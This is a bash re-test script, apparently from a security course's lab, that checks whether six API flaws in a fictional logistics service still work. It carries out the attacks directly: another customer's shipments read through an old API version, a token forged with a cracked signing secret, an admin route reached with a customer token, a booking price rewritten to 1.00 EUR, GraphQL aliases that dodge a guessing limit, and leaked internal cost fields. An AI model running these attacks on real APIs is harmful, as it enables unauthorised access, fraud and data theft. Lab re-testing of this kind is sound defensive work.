#!/bin/bash
# retest.sh: tries the attack behind each of Chapter 20's findings
# again and says whether it still works. Run it from corvane-lab/lab
# on your computer:
#   ../scripts/ch20/retest.sh
# It uses Company B's test client, signs one token for Company A with
# the cracked secret, and cancels the booking it makes. F53a guesses
# six postcodes for CVN-2612-06365: on the unfixed API that counts as
# one failure each run, so more than four runs in 15 minutes trip the
# limit for that reference. LAB ONLY.
docker exec -i -w /root/ch20 kali bash -s <<'IN_KALI'
A=https://api.corvane.example
T=$(./token.sh cvb.json)
report() {  # report ID "what" OPEN|FIXED "evidence"
  printf '%-4s %-34s %-6s %s\n' "$1" "$2" "$3" "${4:0:34}"; }
api() { curl -s -H "Authorization: Bearer $T" "$@"; }
msg='.message // .problems[0] // .error'

# F49: the old v1 API, another customer's shipments
r=$(api $A/v1/customers/90001/shipments | jq -r \
  "if .shipments then \"\(.shipments | length) of 90001's shipments\"
   else $msg end")
case "$r" in *"of 90001"*) s=OPEN ;; *) s=FIXED ;; esac
report F49 "v1: another customer's shipments" $s "$r"

# F50: a token signed with the cracked secret
F=$(./jwt.py sign corvane2024 "{\"iss\": \"$A\", \"sub\": \"cva-erp-test\",
  \"cid\": 90001, \"scope\": \"shipments:read\"}")
r=$(curl -s -H "Authorization: Bearer $F" $A/v2/shipments | jq -r \
  "if .shipments then \"\(.count) shipments of \(.customer_id)\"
   else $msg end")
case "$r" in *"of 90001"*) s=OPEN ;; *) s=FIXED ;; esac
report F50 "forged token (cracked secret)" $s "$r"

# F51: an administration route with a customer's token
r=$(api $A/v2/admin/clients | jq -r \
  "if .clients then \"\(.clients | length) API clients listed\"
   else $msg end")
case "$r" in *listed*) s=OPEN ;; *) s=FIXED ;; esac
report F51 "admin route, customer token" $s "$r"

# F52: mass assignment of a booking's price
id=$(api --json '{"collect": "2027-03-30", "origin": "Hamburg",
  "destination": "Aarhus", "pallets": 4}' $A/v2/bookings | jq .id)
r=$(api -X PATCH --json '{"price_eur": 1.00}' $A/v2/bookings/$id |
  jq -r "if .price_eur then \"price_eur now \(.price_eur)\" else $msg end")
case "$r" in "price_eur now 1"|"price_eur now 1.0") s=OPEN ;; *) s=FIXED ;; esac
report F52 "booking price set by the client" $s "$r"
api -X DELETE $A/v2/bookings/$id >/dev/null

# F53: GraphQL aliases past the tracking limit, and introspection
q=""
for p in 8205 8206 8207 8208 8209 8210; do
  q+="p$p: track(ref: \\\"CVN-2612-06365\\\", postcode: \\\"$p\\\")"
  q+=" { status } "
done
r=$(curl -s --json "{\"query\": \"{ $q}\"}" $A/graphql | jq -r \
  '[.data // {} | to_entries[] | select(.value) | .key] as $hit |
   if ($hit | length) > 0 then "found \($hit[0]) in one request"
   else .errors[0].message end')
case "$r" in found*) s=OPEN ;; *) s=FIXED ;; esac
report F53a "GraphQL: six guesses, one request" $s "$r"
r=$(curl -s --json '{"query": "{ __schema { types { name } } }"}' \
  $A/graphql | jq -r 'if .data.__schema then
    "\(.data.__schema.types | length) types described"
    else .errors[0].message end')
case "$r" in *described) s=OPEN ;; *) s=FIXED ;; esac
report F53b "GraphQL: introspection" $s "$r"

# F54: Corvane's costs in a customer's shipment
r=$(api $A/v2/shipments/CVN-2612-06365 | jq -r \
  'if .carrier_cost_eur then "carrier_cost_eur \(.carrier_cost_eur)"
   else "fields: \(keys_unsorted | join(","))" end')
case "$r" in carrier_cost*) s=OPEN ;; *) s=FIXED ;; esac
report F54 "internal fields in responses" $s "$r"
IN_KALI
